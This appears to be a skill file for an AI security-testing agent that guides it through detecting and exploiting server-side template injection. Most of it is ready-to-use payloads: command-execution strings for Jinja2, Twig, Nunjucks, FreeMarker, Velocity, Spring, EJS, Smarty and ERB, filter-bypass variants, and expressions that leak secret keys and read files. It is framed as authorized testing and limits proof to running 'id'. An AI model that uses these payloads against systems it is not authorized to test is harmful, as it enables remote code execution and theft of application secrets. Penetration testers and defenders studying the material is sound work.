---
name: ssti
description: "Server-Side Template Injection (SSTI) testing. Use when user input is rendered by a server-side template engine and markup like {{7*7}} evaluates (returns 49) server-side — often a path to RCE."
metadata:
  user-invocable: "true"
---

# Server-Side Template Injection (SSTI)

## Start here

Use when text of yours is put into a template before it is rendered: mail, PDF and invoice templates, names in
notification mails, error and 404 pages, previews, CMS pages, "customize your message".

Find it
1. Send each of these alone, in each field, and look at the raw answer with curl (also in the mail or the PDF):
   {{48211*7}}   ${48211*7}   <%= 48211*7 %>   #{48211*7}   {48211*7}   @(48211*7)
   337477 = evaluated. Use this sum and not 7*7: 49 stands on many pages.
2. No sum? Break it: ${{<%[%'"}}%\  and read the error: it often names the engine (jinja2, Twig, freemarker, mako).
   Maybe you are already inside an expression: try  x}}{{48211*7}}  or for a name  user.name*1
3. Which engine?
   {{7*'7'}}      7777777 = Jinja2        49 = Twig or Nunjucks
   ${7*7}         FreeMarker, Mako, Java expressions (Spring)
   <%= 7*7 %>     ERB (Ruby), EJS (Node)
   {7*7}          Smarty: {$smarty.version}          @(7*7)  Razor (.NET)
   #set($x=7*7)$x Velocity                           #{7*7}  Pug, Java expressions
4. Then one harmless command:
   Jinja2      {{cycler.__init__.__globals__.os.popen('id').read()}}
   Twig        {{['id']|map('system')|join}}
   Nunjucks    {{range.constructor("return process.mainModule.require('child_process').execSync('id')")()}}
   FreeMarker  ${"freemarker.template.utility.Execute"?new()("id")}
   Mako        ${self.module.cache.util.os.popen('id').read()}
   ERB         <%= `id` %>
   EJS         <%= process.mainModule.require('child_process').execSync('id') %>
   Smarty      {system('id')}   up to version 4; version 5 refuses it
In osm, prove_injection (kind template) does this for one parameter.

Filtered: no . or _ : brackets, |attr() and \x5f (below). No output: a callback (prove_callback) or sleep 0 against 5.

Proof
- The sum in the raw answer, then the line of id. Nothing more on a real program: no file written, no shell.
- The engine evaluates but gives no code (Liquid, Mustache, Handlebars, a sandbox)? Show what it reads that you should not
  see, such as {{config}}, and don't call it RCE.

Do not report
- The sum done in the browser: Angular and Vue calculate {{7*7}} too. If curl still shows {{48211*7}}, it is not ssti,
  but maybe xss.
- A template that you may edit by design and that only you see, if nothing but its own variables can be reached.
- An error 500 after {{ with nothing more.

## Reference

### Jinja2 (Python, Flask)

```jinja
{{config}}   {{config.SECRET_KEY}}                        the key signs the session cookie (flask-unsign)
{{lipsum.__globals__['os'].popen('id').read()}}
{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}          Flask only
{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}
```

Without `.`, or without `_`:

```jinja
{{cycler['\x5f\x5finit\x5f\x5f']['\x5f\x5fglobals\x5f\x5f']['os']['popen']('id')['read']()}}
{{lipsum|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
```

Without quotes or words: take them from the address (Flask): `{{lipsum|attr(request.args.g)}}` with `&g=__globals__`.
A word is cut out: `'o'~'s'` or `'o'+'s'`. No `{{`: `{% if cycler.__init__.__globals__.os.popen('id').read()[:3]=='uid' %}q7x{% endif %}`

The way over `''.__class__.__mro__[1].__subclasses__()` needs an index that changes with the Python version and the loaded
modules: list them and look for `Popen` on the target, don't copy a number.

### Twig (PHP)

```twig
{{['id']|map('system')|join}}     {{['id']|filter('system')|join}}
{{dump(app)}}     {{app.request.server.all|join(',')}}            Symfony: information only
{{'/etc/hostname'|file_excerpt(1,30)}}                            Symfony
```

### Java

```
FreeMarker   <#assign c="freemarker.template.utility.Execute"?new()>${c("id")}
Velocity     #set($x='')#set($p=$x.class.forName('java.lang.Runtime').getRuntime().exec('id'))$p.waitFor()
             #set($s=$x.class.forName('java.util.Scanner').getConstructor($x.class.forName('java.io.InputStream')).newInstance($p.inputStream))$s.nextLine()
Spring       ${T(java.lang.Runtime).getRuntime().exec('id')}      shows an object, not the output; newer versions refuse T()
Groovy       <%= 'id'.execute().text %>
```

### Node

```
EJS, Pug     <%= global.process.mainModule.require('child_process').execSync('id') %>     #{global.process.mainModule.require('child_process').execSync('id')}
Handlebars   {{this}} {{@root}}        information; code only in old versions or through prototype-pollution
```

`process.mainModule` is empty in ES modules. There `process.getBuiltinModule('child_process')` works (Node 22.3 and later).

### Others

```
Smarty 4     {$smarty.version}   {system('id')}              {php} tags are gone since version 3
Razor        @(7*7)   @System.Environment.MachineName
Blade        {{ }} escapes and runs only what stands in the source: your text must be compiled (Blade::render)
ERB          <%= File.read('/etc/hostname') %>
Go           {{.}} shows the data given to the template, {{printf "%s" "q7x"}} prints; {{7*7}} is an error. No code by itself.
Liquid       {{ 7 | times: 7 }}     no code
```

### In the source

- User text inside the template's text: `render_template_string("Hi " + name)`, `Template(name)`, `createTemplate($x)`,
  `ejs.render(x)`, `ERB.new(x)`, `new Template("n", x, cfg)`, `Velocity.evaluate(..., x)`. As a variable of a fixed template it is safe.
- Fix to name in the report: pass it as a variable; templates written by users only in an engine without code (Liquid, Mustache).

### Tools

- [SSTImap](https://github.com/vladko312/SSTImap): python3 sstimap.py -u "https://TARGET/page?name=John"
- [TInjA](https://github.com/Hackmanit/TInjA): tinja url -u "http://TARGET/?name=John"

### References

- https://portswigger.net/research/server-side-template-injection
- https://podalirius.net/fr/articles/python-vulnerabilities-code-execution-in-jinja-templates/
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection

## Also: Django
- Django refuses names that begin with _. Leaks: {{ messages.storages.0.signer.key }} holds SECRET_KEY, {{ request.user.password }}, {{ settings.SECRET_KEY }}.
